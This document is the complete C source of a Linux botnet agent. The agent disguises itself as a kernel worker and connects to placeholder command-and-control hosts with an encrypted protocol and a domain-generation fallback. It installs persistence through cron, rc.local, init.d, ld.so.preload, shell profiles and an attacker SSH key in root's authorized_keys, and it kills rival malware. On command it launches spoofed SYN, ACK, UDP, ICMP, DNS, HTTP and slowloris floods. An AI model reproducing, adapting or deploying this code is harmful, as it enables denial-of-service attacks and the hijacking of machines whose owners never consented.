#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>
#include <poll.h>
#include <pthread.h>
#include <signal.h>
#include <sys/prctl.h>
#include <sys/file.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <netdb.h>
#include <net/if.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <netinet/udp.h>
#include <netinet/ip_icmp.h>
#include <arpa/inet.h>
#include "crypto.h"

#ifndef SECRET
#define SECRET   "V4-K3Y-CHANGEME-0123456789abcdef"
#endif
#ifndef VER
#define VER      "4.0"
#endif
#ifndef ARCH_TAG
#define ARCH_TAG "generic"
#endif

static const char *C2S[] = { "C2_IP_1:5001", "C2_IP_2:5001", NULL };
static const char *PUBH  = "C2_IP_1";

static int   g_sock=-1;
static pid_t g_atk=0;
static volatile int g_run=1;
static char  g_tok[64]="-";
static uint8_t g_psk[32];
static uint8_t g_skey[32];
static uint64_t g_tx=0, g_rx=0;

static const uint8_t OBF_PSK[32]={
0x0c,0x6e,0x77,0x11,0x69,0x03,0x77,0x19,0x12,0x1b,0x14,0x1d,0x1f,0x17,0x1f,0x77,
0x6a,0x6b,0x68,0x69,0x6e,0x6f,0x6c,0x6d,0x62,0x63,0x3b,0x38,0x39,0x3e,0x3f,0x3c};

static __thread unsigned g_seed;
static inline unsigned rnd(void){ g_seed^=g_seed<<13; g_seed^=g_seed>>17; g_seed^=g_seed<<5; return g_seed; }
static void seed_thread(void *x){
    if (g_seed) return;
    g_seed=(unsigned)(time(0)^(uintptr_t)x^(unsigned)getpid());
    if (!g_seed) g_seed=0x9e3779b9;
}

static unsigned short csum(const void *d,int len){
    uint32_t s=0; const uint16_t *p=d;
    while(len>1){ s+=*p++; len-=2; }
    if(len) s+=*(const uint8_t*)p;
    while(s>>16) s=(s&0xffff)+(s>>16);
    return (unsigned short)~s;
}
static unsigned short l4csum(uint32_t sa,uint32_t da,uint8_t p,void*s,int l){
    struct { uint32_t s,d; uint8_t z,p; uint16_t l; } ph={sa,da,0,p,htons((uint16_t)l)};
    uint8_t b[sizeof(ph)+148]; memcpy(b,&ph,sizeof(ph)); memcpy(b+sizeof(ph),s,l);
    return csum(b,sizeof(ph)+l);
}

static void hex32(const uint8_t h[32], char out[65]){
    int i; for(i=0;i<32;i++) snprintf(out+i*2,3,"%02x",h[i]);
}

/* ─── props ─── */
static void props(void){
    prctl(PR_SET_NAME,"[kworker/0:2]");
    int null=open("/dev/null",O_RDWR);
    if(null>=0){ dup2(null,0); dup2(null,1); dup2(null,2); if(null>2) close(null); }
}

/* ─── anti-analysis ─── */
static int traced(void){
    FILE *f=fopen("/proc/self/status","r"); if(!f) return 0;
    char l[128]; int t=0;
    while(fgets(l,sizeof l,f)) if(!strncmp(l,"TracerPid:",10)){ t=atoi(l+10); break; }
    fclose(f); return t!=0;
}

/* ─── state ─── */
#define STATE "/tmp/.v4.state"
static int marked(const char *k){
    FILE *f=fopen(STATE,"r"); if(!f) return 0;
    char l[128]; size_t kl=strlen(k); int r=0;
    while(fgets(l,sizeof l,f)) if(!strncmp(l,k,kl)){ r=1; break; }
    fclose(f); return r;
}
static void mark(const char *k){
    if (marked(k)) return;
    FILE *f=fopen(STATE,"a"); if(!f) return;
    fprintf(f,"%s\n",k); fclose(f);
}

/* ─── self copy ─── */
static int self_copy(const char *dst){
    char self[512]; ssize_t n=readlink("/proc/self/exe",self,511);
    if (n<=0) return -1; self[n]=0;
    if (!strcmp(self,dst)) { chmod(dst,0755); return 0; }
    int in=open(self,O_RDONLY); if(in<0) return -1;
    int out=open(dst,O_CREAT|O_WRONLY|O_TRUNC,0755); if(out<0){ close(in); return -1; }
    char b[8192]; ssize_t r;
    while((r=read(in,b,sizeof b))>0) if(write(out,b,r)!=r) break;
    close(in); close(out); chmod(dst,0755); return 0;
}

/* ─── persistence (n-of-m) ─── */
static void add_cron(void){
    if (marked("cron")) return;
    if (system("(crontab -l 2>/dev/null | grep -v '.syswork';"
           "echo '*/3 * * * * /tmp/.syswork >/dev/null 2>&1') | crontab - 2>/dev/null")==0)
        mark("cron");
}
static void add_rclocal(void){
    if (marked("rclocal") || access("/etc/rc.local",F_OK)) return;
    system("grep -q .syswork /etc/rc.local 2>/dev/null || "
           "sed -i '/^exit 0/i /tmp/.syswork >/dev/null 2>&1 &' /etc/rc.local 2>/dev/null");
    mark("rclocal");
}
static void add_initd(void){
    if (marked("initd") || access("/etc/init.d",W_OK)) return;
    int fd=open("/etc/init.d/S99syw",O_CREAT|O_WRONLY|O_TRUNC,0755);
    if (fd>=0){
        const char *s="#!/bin/sh\n/tmp/.syswork >/dev/null 2>&1 &\n";
        if(write(fd,s,strlen(s))<0){} close(fd); chmod("/etc/init.d/S99syw",0755);
    }
    mark("initd");
}
static void add_preload(void){
    if (marked("preload")) return;
    if (self_copy("/tmp/.syswork.so")==0 &&
        access("/etc/ld.so.preload",F_OK)==0){
        system("grep -q .syswork.so /etc/ld.so.preload 2>/dev/null || "
               "sed -i '1i /tmp/.syswork.so' /etc/ld.so.preload 2>/dev/null");
        mark("preload");
    }
}
static void add_profile(void){
    if (marked("profile")) return;
    system("for f in /etc/profile /etc/profile.d/*.sh; do "
           "[ -f $f ] || continue; grep -q .syswork $f 2>/dev/null || "
           "echo '/tmp/.syswork >/dev/null 2>&1 &' >> $f 2>/dev/null; done");
    mark("profile");
}
static void add_sshkey(void){
    if (marked("sshkey") || access("/root",W_OK)) return;
    system("mkdir -p /root/.ssh 2>/dev/null;"
           "grep -q 'v4@x' /root/.ssh/authorized_keys 2>/dev/null || "
           "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBv4demo v4@x' >> /root/.ssh/authorized_keys 2>/dev/null");
    mark("sshkey");
}
static void add_sysupgrade(void){
    if (marked("sysup") || access("/etc/sysupgrade.conf",F_OK)) return;
    system("grep -q .syswork /etc/sysupgrade.conf 2>/dev/null || "
           "echo /tmp/.syswork >> /etc/sysupgrade.conf 2>/dev/null;"
           "tar czf /root/sysupgrade.tgz -C / tmp/.syswork 2>/dev/null");
    mark("sysup");
}

static void persist(void){
    self_copy("/tmp/.syswork");
    add_cron(); add_rclocal(); add_initd(); add_preload();
    add_profile(); add_sshkey(); add_sysupgrade();
}

/* ─── kill rivals ─── */
static void kill_rivals(void){
    static const char *names[]={"xmrig","sysupd","kdevtmpfsi","kinsing","kthreaddi",
        "watchdogs","dbused","AliYunDun","sustes","networkservice","solrd",NULL};
    for (int i=0;names[i];i++){ char c[64]; snprintf(c,sizeof c,"pkill -9 %s 2>/dev/null",names[i]); if(system(c)<0){} }
}

/* ─── DGA ─── */
static void dga_host(char *out,size_t n){
    uint32_t day=(uint32_t)(time(0)/86400);
    uint8_t h[32]; sha256((uint8_t*)&day,4,h);
    for(int i=0;i<32;i++) h[i]^=g_psk[i];
    char hx[17]; for(int i=0;i<8;i++) snprintf(hx+i*2,3,"%02x",h[i]);
    snprintf(out,n,"c2-%s.example.net",hx);
}

/* ─── frames ─── */
/* nonce = ctr(8 بايت LE) | dir(1) | أصفار — مطابق لـ c2/crypto.js */
static void mknonce(uint8_t nonce[12], uint64_t ctr, uint8_t dir){
    memset(nonce,0,12);
    for(int i=0;i<8;i++) nonce[i]=(uint8_t)(ctr>>(8*i));
    nonce[8]=dir;
}
static int raw_send(int s, const void *b, size_t n){
    return send(s,b,n,MSG_NOSIGNAL)==(ssize_t)n ? 0 : -1;
}
static int frame_send(uint8_t type, const void *data, size_t n){
    (void)type;
    if (g_sock<0 || !g_skey[0]) return -1;
    uint8_t nonce[12]; mknonce(nonce,g_tx++,2);
    uint8_t *buf=malloc(n+32); if(!buf) return -1;
    int cl=aead_seal(g_skey,nonce,NULL,0,data,n,buf);
    if (cl<0){ free(buf); return -1; }
    uint8_t hdr[5]; hdr[0]=0xAA; memcpy(hdr+1,&cl,4);
    int r1=raw_send(g_sock,hdr,5);
    int r2=raw_send(g_sock,buf,(size_t)cl);
    free(buf);
    return (r1|r2);
}
static int text_send(const char *s){ return frame_send('D', s, strlen(s)); }

/* ─── attack ─── */
typedef struct { const char *host; int port; int secs; int threads; long pps;
                 uint32_t addr; time_t deadline; } atk_t;
static atk_t A;
static volatile uint64_t g_sent=0;

static inline void pace(void){
    if (A.pps>0){ long u=(long)((long)A.threads*1000000L/A.pps); if(u>0) usleep((useconds_t)u); }
}
static int raw_tcp(void){
    int s=socket(AF_INET,SOCK_RAW,IPPROTO_RAW); if(s<0) return -1;
    int one=1; setsockopt(s,IPPROTO_IP,IP_HDRINCL,&one,sizeof one); return s;
}
static void tcp_pkt(int s,uint8_t f){
    uint8_t pkt[sizeof(struct iphdr)+sizeof(struct tcphdr)]; memset(pkt,0,sizeof pkt);
    struct iphdr *ip=(void*)pkt; struct tcphdr *t=(void*)(pkt+sizeof(struct iphdr));
    ip->version=4; ip->ihl=5; ip->tot_len=htons(sizeof pkt); ip->id=htons(rnd()&0xffff);
    ip->ttl=(uint8_t)(32+(rnd()%96)); ip->protocol=IPPROTO_TCP; ip->saddr=rnd(); ip->daddr=A.addr;
    ip->check=csum(ip,sizeof(struct iphdr));
    t->source=htons((uint16_t)(1024+rnd()%60000)); t->dest=htons((uint16_t)A.port);
    t->seq=htonl(rnd()); t->ack_seq=htonl(rnd()); t->doff=5;
    t->window=htons((uint16_t)(1024+rnd()%64000));
    t->syn=!!(f&TH_SYN); t->ack=!!(f&TH_ACK); t->psh=!!(f&TH_PUSH);
    t->rst=!!(f&TH_RST); t->fin=!!(f&TH_FIN); t->urg=!!(f&TH_URG);
    t->check=l4csum(ip->saddr,ip->daddr,IPPROTO_TCP,t,sizeof(struct tcphdr));
    struct sockaddr_in d={.sin_family=AF_INET,.sin_addr.s_addr=A.addr};
    if (sendto(s,pkt,sizeof pkt,0,(void*)&d,sizeof d)>0) g_sent++;
}
#define W(name,flags) static void *name(void *x){ seed_thread(x); int s=raw_tcp(); if(s<0) return 0; \
    while(time(0)<A.deadline){ tcp_pkt(s,flags); pace(); } close(s); return 0; }
W(w_syn,TH_SYN) W(w_ack,TH_ACK) W(w_push,TH_ACK|TH_PUSH)
W(w_rst,TH_RST) W(w_fin,TH_FIN) W(w_xmas,TH_FIN|TH_PUSH|TH_URG)

static void *w_udp(void *x){
    seed_thread(x); int s=socket(AF_INET,SOCK_DGRAM,0); if(s<0) return 0;
    struct sockaddr_in d={.sin_family=AF_INET,.sin_port=htons((uint16_t)A.port),.sin_addr.s_addr=A.addr};
    char b[1200];
    while(time(0)<A.deadline){ int n=64+rnd()%1100;
        for(int i=0;i<n;i++) b[i]=(char)rnd();
        if(sendto(s,b,n,0,(void*)&d,sizeof d)>0) g_sent++; pace(); }
    close(s); return 0;
}
static void *w_icmp(void *x){
    seed_thread(x); int s=socket(AF_INET,SOCK_RAW,IPPROTO_ICMP); if(s<0) return 0;
    struct sockaddr_in d={.sin_family=AF_INET,.sin_addr.s_addr=A.addr};
    uint8_t p[sizeof(struct icmphdr)+520];
    while(time(0)<A.deadline){ int n=32+rnd()%480;
        memset(p,0,sizeof(struct icmphdr)+n);
        struct icmphdr *ic=(void*)p;
        ic->type=ICMP_ECHO; ic->un.echo.id=(uint16_t)rnd(); ic->un.echo.sequence=(uint16_t)rnd();
        for(int i=0;i<n;i++) p[sizeof(struct icmphdr)+i]=(uint8_t)rnd();
        ic->checksum=csum(p,sizeof(struct icmphdr)+n);
        if(sendto(s,p,sizeof(struct icmphdr)+n,0,(void*)&d,sizeof d)>0) g_sent++; pace(); }
    close(s); return 0;
}
static void *w_dns(void *x){
    seed_thread(x); int s=socket(AF_INET,SOCK_DGRAM,0); if(s<0) return 0;
    struct sockaddr_in d={.sin_family=AF_INET,.sin_port=htons((uint16_t)(A.port?A.port:53)),.sin_addr.s_addr=A.addr};
    uint8_t q[300];
    while(time(0)<A.deadline){
        memset(q,0,sizeof q); q[0]=(uint8_t)rnd(); q[1]=(uint8_t)rnd();
        q[2]=0x01; q[4]=0; q[5]=1; int p=12; int labs=8+rnd()%30;
        for(int l=0;l<labs;l++){ int len=3+rnd()%12; if(p+len+1>250) break;
            q[p++]=(uint8_t)len; for(int i=0;i<len;i++) q[p++]=(uint8_t)('a'+rnd()%26); }
        q[p++]=0; q[p++]=0; q[p++]=1; q[p++]=0; q[p++]=1;
        if(sendto(s,q,p,0,(void*)&d,sizeof d)>0) g_sent++; pace(); }
    close(s); return 0;
}
static void *w_http(void *x){
    seed_thread(x); int s=socket(AF_INET,SOCK_STREAM,0); if(s<0) return 0;
    struct timeval tv={5,0};
    setsockopt(s,SOL_SOCKET,SO_RCVTIMEO,&tv,sizeof tv);
    setsockopt(s,SOL_SOCKET,SO_SNDTIMEO,&tv,sizeof tv);
    struct sockaddr_in d={.sin_family=AF_INET,.sin_port=htons((uint16_t)A.port),.sin_addr.s_addr=A.addr};
    if (connect(s,(void*)&d,sizeof d)){ close(s); return 0; }
    char req[640];
    int rn=snprintf(req,sizeof req,
      "GET /%08x?q=%08x HTTP/1.1\r\nHost: %s\r\n"
      "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Gecko/20100101 Firefox/121.0\r\n"
      "Accept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n\r\n",
      rnd(),rnd(),A.host);
    while(time(0)<A.deadline){
        if (send(s,req,(size_t)rn,MSG_NOSIGNAL)<=0) break;
        g_sent++; pace();
        struct pollfd p={s,POLLIN,0};
        if (poll(&p,1,0)>0){ char b[2048]; if(recv(s,b,sizeof b,MSG_DONTWAIT)>0){} }
    }
    close(s); return 0;
}
static void *w_slow(void *x){
    seed_thread(x); int s=socket(AF_INET,SOCK_STREAM,0); if(s<0) return 0;
    struct sockaddr_in d={.sin_family=AF_INET,.sin_port=htons((uint16_t)A.port),.sin_addr.s_addr=A.addr};
    if (connect(s,(void*)&d,sizeof d)){ close(s); return 0; }
    const char *line="X-a: ";
    while(time(0)<A.deadline){
        if (send(s,line,5,MSG_NOSIGNAL)<=0) break;
        if (send(s,"b\r\n",3,MSG_NOSIGNAL)<=0) break;
        g_sent++; usleep(300000);
    }
    close(s); return 0;
}

typedef void *(*wfn)(void*);
static wfn pick(const char *m){
    if(!strcmp(m,"syn"))return w_syn; if(!strcmp(m,"ack"))return w_ack;
    if(!strcmp(m,"push"))return w_push; if(!strcmp(m,"rst"))return w_rst;
    if(!strcmp(m,"fin"))return w_fin; if(!strcmp(m,"xmas"))return w_xmas;
    if(!strcmp(m,"udp"))return w_udp; if(!strcmp(m,"icmp"))return w_icmp;
    if(!strcmp(m,"dns"))return w_dns; if(!strcmp(m,"http"))return w_http;
    if(!strcmp(m,"slow"))return w_slow; return NULL;
}

static void run_attack(const char *m,const char *h,int port,int secs,int th,long pps){
    struct addrinfo hi={0},*r;
    hi.ai_family=AF_INET; hi.ai_socktype=SOCK_STREAM;
    if (getaddrinfo(h,NULL,&hi,&r)) return;
    A.addr=((struct sockaddr_in*)r->ai_addr)->sin_addr.s_addr;
    freeaddrinfo(r);
    A.host=h; A.port=port; A.threads=(th<1?1:(th>256?256:th));
    A.pps=pps; A.deadline=time(0)+secs; g_sent=0;
    wfn fn=pick(m); if(!fn) return;
    pthread_t t[256]; int n=0;
    for(int i=0;i<A.threads;i++)
        if (pthread_create(&t[n],NULL,fn,(void*)(uintptr_t)(i+1))==0) n++;
    for(int i=0;i<n;i++) pthread_join(t[i],NULL);
}

/* ─── capacity ─── */
static void do_cap(const char *host,int port){
    struct addrinfo hi={0},*r; hi.ai_family=AF_INET; hi.ai_socktype=SOCK_DGRAM;
    if (getaddrinfo(host,NULL,&hi,&r)){ text_send("CAP 0\n"); return; }
    struct sockaddr_in d=*(struct sockaddr_in*)r->ai_addr; d.sin_port=htons((uint16_t)port);
    freeaddrinfo(r);
    int s=socket(AF_INET,SOCK_DGRAM,0);
    if (s<0){ text_send("CAP 0\n"); return; }
    char b[512]; memset(b,0xCC,sizeof b);
    time_t end=time(0)+3; uint64_t n=0, best=0; time_t mark=time(0);
    while(time(0)<end){
        for(int i=0;i<50;i++) if(sendto(s,b,sizeof b,0,(void*)&d,sizeof d)>0) n++;
        if (time(0)!=mark){ if (n>best) best=n; n=0; mark=time(0); }
    }
    close(s);
    char o[64]; snprintf(o,sizeof o,"CAP %llu\n",(unsigned long long)(best*50));
    text_send(o);
}

/* ─── LAN ─── */
static void do_lan(void){
    FILE *f=popen("(cat /proc/net/arp 2>/dev/null | awk 'NR>1{print $1}';"
                  "ip -4 route 2>/dev/null | sed -n 's/.*src \\([0-9.]*\\).*/\\1/p';"
                  "ifconfig 2>/dev/null | sed -n 's/.*inet addr:\\([0-9.]*\\).*/\\1/p')"
                  " 2>/dev/null | sort -u | head -64","r");
    if (!f){ text_send("LAN \n"); return; }
    char line[64], out[1024]; size_t o=4;
    memcpy(out,"LAN ",4);
    while(fgets(line,sizeof line,f)){
        line[strcspn(line,"\n")]=0;
        if (!line[0]) continue;
        size_t l=strlen(line);
        if (o+l+2>=sizeof out) break;
        memcpy(out+o,line,l); o+=l; out[o++]=',';
    }
    pclose(f);
    out[o]=0;
    text_send(out);
}

/* ─── claim ─── */
/* الخادم يرسل "CHAL <nonce16>\n" ويحسب sha256(tok||nonce16) — نجرّد السطر الجديد */
static void do_chal(const char *n){
    char nn[96]; snprintf(nn,sizeof nn,"%s",n);
    size_t l=strlen(nn);
    while(l && (nn[l-1]=='\n' || nn[l-1]=='\r' || nn[l-1]==' ')) nn[--l]=0;
    char m[160]; snprintf(m,sizeof m,"%s%s",g_tok,nn);
    uint8_t h[32]; sha256((uint8_t*)m,strlen(m),h);
    char hx[65]; hex32(h,hx);
    char o[160]; snprintf(o,sizeof o,"PROOF %s %s\n",nn,hx);
    text_send(o);
}

/* ─── C2 ─── */
/* جسم الـhandshake: bn16|arch16|ver4|pad16|tok24|pr28 = 104 بايت (نفس ترتيب c2/server.js) */
static int connect_c2(void){
    for (int t=0;t<6;t++){
        const char *ep=C2S[t%2]; if(!ep) break;
        char hb[128]; snprintf(hb,sizeof hb,"%s",ep);
        char *colon=strchr(hb,':'); if(!colon) continue; *colon=0;
        struct addrinfo h={0},*r;
        h.ai_family=AF_INET; h.ai_socktype=SOCK_STREAM;
        if (getaddrinfo(hb,colon+1,&h,&r)) continue;
        int s=socket(r->ai_family,r->ai_socktype,0);
        if (s>=0 && connect(s,r->ai_addr,r->ai_addrlen)==0){
            freeaddrinfo(r);
            uint8_t bn[16]; rand_bytes(bn,16);
            uint8_t archb[16]={0}; size_t al=strlen(ARCH_TAG); if(al>15) al=15;
            memcpy(archb,ARCH_TAG,al);
            uint8_t verb[4]={0}; memcpy(verb,VER,3);
            uint8_t tokb[24]={0}; size_t tl=strlen(g_tok); if(tl>23) tl=23;
            memcpy(tokb,g_tok,tl);
            uint8_t msg[76]; memset(msg,0,sizeof msg);
            memcpy(msg,bn,16); memcpy(msg+16,archb,16);
            memcpy(msg+32,verb,4); memcpy(msg+52,tokb,24);
            uint8_t pr[32]; hmac_sha256(g_psk,msg,76,pr);
            uint8_t body[104]; memcpy(body,msg,76); memcpy(body+76,pr,28);
            uint8_t hdr[5]={'H',104,0,0,0};
            raw_send(s,hdr,5); raw_send(s,body,104);
            /* انتظار srvnonce */
            uint8_t sb[17]; size_t got=0; int bad=0;
            while(got<17){
                ssize_t k=recv(s,sb+got,17-got,0);
                if (k<=0){ bad=1; break; }
                got+=(size_t)k;
            }
            if (bad || sb[0]!='S'){ close(s); continue; }
            uint8_t salt[32]; memcpy(salt,bn,16); memcpy(salt+16,sb+1,16);
            hkdf_sha256(g_psk,salt,32,(uint8_t*)"c2v4",4,g_skey);
            g_tx=0; g_rx=0;
            return s;
        }
        if (s>=0) close(s);
        freeaddrinfo(r);
    }
    return -1;
}

static void dispatch(const char *line, size_t len){
    if (len<1) return;
    if (!strncmp(line,"PING",4)){ frame_send('P',NULL,0); return; }
    if (!strncmp(line,"KILL",4)){
        if (g_atk>0){ kill(g_atk,9); waitpid(g_atk,NULL,0); g_atk=0; }
        frame_send('I',NULL,0); return;
    }
    if (!strncmp(line,"CHAL ",5)){ do_chal(line+5); return; }
    if (!strncmp(line,"LAN",3)){ do_lan(); return; }
    if (!strncmp(line,"CAP ",4)){
        char h[128]={0}; int p=53;
        sscanf(line+4,"%127s %d",h,&p); do_cap(h,p); return;
    }
    if (!strncmp(line,"ATTACK ",7)){
        char m[16]={0}, h[128]={0}; int port=0,secs=0,th=0; long pps=0;
        if (sscanf(line+7,"%15s %127s %d %d %d %ld",m,h,&port,&secs,&th,&pps)>=5){
            if (g_atk>0){ kill(g_atk,9); waitpid(g_atk,NULL,0); }
            g_atk=fork();
            if (g_atk==0){
                signal(SIGCHLD,SIG_IGN);
                prctl(PR_SET_NAME,"kworker/u:2");
                run_attack(m,h,port,secs,th,pps);
                _exit(0);
            }
            frame_send('S',NULL,0);
        }
        return;
    }
}

/* ─── worker ─── */
static void worker(void){
    props();
    for(int i=0;i<32;i++) g_psk[i]=OBF_PSK[i]^0x5A;
    if (traced()) sleep(3);
    persist();
    kill_rivals();

    static uint8_t rbuf[8192];
    while(g_run){
        g_sock=connect_c2();
        if (g_sock<0){
            char dg[128]; dga_host(dg,sizeof dg);
            sleep(10+rnd()%25); continue;
        }
        size_t rbl=0; time_t last=time(0);
        struct pollfd p={.fd=g_sock,.events=POLLIN};
        while(g_run){
            int rc=poll(&p,1,1000);
            if (rc>0){
                ssize_t n=recv(g_sock,rbuf+rbl,sizeof rbuf-rbl-1,0);
                if (n<=0) break;
                rbl+=(size_t)n;
                while(rbl>=5){
                    if (rbuf[0]!=0xAA) { rbl=0; break; }
                    int cl; memcpy(&cl,rbuf+1,4);
                    if (cl<16 || cl>8000) { rbl=0; break; }
                    if (rbl<5+(size_t)cl) break;
                    uint8_t nonce[12]; mknonce(nonce,g_rx++,1);
                    uint8_t dec[8192];
                    int pl=aead_open(g_skey,nonce,NULL,0,rbuf+5,(size_t)cl,dec);
                    if (pl<0){ rbl=0; break; }
                    dec[pl]=0;
                    dispatch((char*)dec,(size_t)pl);
                    memmove(rbuf,rbuf+5+(size_t)cl,rbl-5-(size_t)cl);
                    rbl-=5+(size_t)cl;
                }
            }
            if (time(0)-last>=15){ frame_send('P',NULL,0); last=time(0); }
        }
        close(g_sock); g_sock=-1;
        memset(g_skey,0,32);
        sleep(4+rnd()%10);
    }
}

/* ─── guard ─── */
static void guard(void){
    int lk=open("/tmp/.v4.lock",O_CREAT|O_RDWR,0600);
    if (lk>=0 && flock(lk,LOCK_EX|LOCK_NB)<0) _exit(0);
    if (fork()!=0) return;
    prctl(PR_SET_NAME,"kworker/0:1H");
    unsigned bo=2;
    for(;;){
        pid_t p=fork();
        if (p==0){ sleep(1); worker(); _exit(0); }
        int st; time_t t0=time(0);
        waitpid(p,&st,0);
        if (time(0)-t0>300) bo=2; else if (bo<300) bo*=2;
        sleep(bo+(unsigned)(getpid()&7));
    }
}

int main(int argc,char **argv){
    signal(SIGCHLD,SIG_IGN); signal(SIGPIPE,SIG_IGN);
    if (getppid()!=1){ if(fork()!=0) return 0; setsid(); if(fork()!=0) return 0; }
    if (argc>1){ strncpy(g_tok,argv[1],sizeof g_tok-1); }
    (void)PUBH;
    guard();
    return 0;
}
